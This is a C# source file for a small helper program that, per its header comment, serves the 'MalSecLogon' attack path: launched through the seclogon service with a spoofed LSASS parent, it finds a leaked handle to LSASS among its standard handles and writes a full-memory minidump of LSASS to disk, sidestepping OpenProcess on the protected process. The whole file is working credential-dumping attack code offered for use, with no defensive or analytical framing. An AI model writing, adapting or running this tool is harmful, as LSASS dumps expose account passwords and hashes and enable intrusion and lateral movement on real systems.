// WsDumpHost.exe - tiny helper for the MalSecLogon (seclogon handle-leak) LSASS dump path.
// Launched by seclogon through CreateProcessWithLogonW with STARTUPINFO std handles set to
// handle values that exist in LSASS's handle table (with the caller PID spoofed to LSASS).
// seclogon duplicates those handles into this process, so one of our std handles is a
// PROCESS_VM_READ-capable handle to LSASS that we can pass straight to MiniDumpWriteDump
// without ever calling OpenProcess on the protected LSASS process.
// Usage: WsDumpHost.exe <lsass_pid> <dump_path> [dump_type]
using System;
using System.IO;
using System.Runtime.InteropServices;

internal static class WsDumpHost
{
    private const int STD_INPUT_HANDLE = -10;
    private const int STD_OUTPUT_HANDLE = -11;
    private const int STD_ERROR_HANDLE = -12;
    private const uint GENERIC_WRITE = 0x40000000;
    private const uint CREATE_ALWAYS = 2;
    private const uint FILE_ATTRIBUTE_NORMAL = 0x80;

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr GetStdHandle(int nStdHandle);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern uint GetProcessId(IntPtr process);
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern IntPtr CreateFileW(string path, uint access, uint share, IntPtr sa, uint disposition, uint flags, IntPtr template);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool DeleteFileW(string path);
    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
    private static extern IntPtr LoadLibraryA(string name);
    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, SetLastError = true)]
    private static extern IntPtr GetProcAddress(IntPtr mod, string proc);

    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    private delegate bool MiniDumpWriteDumpDelegate(IntPtr hProcess, uint pid, IntPtr hFile, uint dumpType, IntPtr exceptionParam, IntPtr userStreamParam, IntPtr callbackParam);

    private static int Main(string[] args)
    {
        if (args == null || args.Length < 2) return 2;
        int pid;
        if (!int.TryParse(args[0], out pid) || pid <= 0) return 2;
        string path = args[1];
        uint dumpType = 2; // MiniDumpWithFullMemory
        if (args.Length > 2) uint.TryParse(args[2], out dumpType);
        IntPtr dbg = LoadLibraryA("dbghelp.dll");
        IntPtr fn = dbg != IntPtr.Zero ? GetProcAddress(dbg, "MiniDumpWriteDump") : IntPtr.Zero;
        if (fn == IntPtr.Zero) return 3;
        MiniDumpWriteDumpDelegate dump = (MiniDumpWriteDumpDelegate)Marshal.GetDelegateForFunctionPointer(fn, typeof(MiniDumpWriteDumpDelegate));

        IntPtr[] handles = new IntPtr[]
        {
            GetStdHandle(STD_INPUT_HANDLE),
            GetStdHandle(STD_OUTPUT_HANDLE),
            GetStdHandle(STD_ERROR_HANDLE),
        };
        for (int i = 0; i < handles.Length; i++)
        {
            IntPtr h = handles[i];
            if (h == IntPtr.Zero || h.ToInt64() == -1) continue;
            bool dup = false;
            for (int j = 0; j < i; j++)
            {
                if (handles[j] == h) { dup = true; break; }
            }
            if (dup) continue;
            uint gotPid;
            try { gotPid = GetProcessId(h); }
            catch (Exception) { continue; }
            if (gotPid == 0 || gotPid != (uint)pid) continue;
            IntPtr hFile = CreateFileW(path, GENERIC_WRITE, 0, IntPtr.Zero, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, IntPtr.Zero);
            if (hFile == IntPtr.Zero || hFile.ToInt64() == -1) continue;
            bool ok = false;
            try
            {
                ok = dump(h, (uint)pid, hFile, dumpType, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);
            }
            catch (Exception)
            {
                ok = false;
            }
            finally
            {
                CloseHandle(hFile);
            }
            if (ok)
            {
                try
                {
                    FileInfo fi = new FileInfo(path);
                    if (fi.Exists && fi.Length > 0) return 0;
                }
                catch (Exception) { }
            }
            try { DeleteFileW(path); } catch (Exception) { }
        }
        return 1;
    }
}
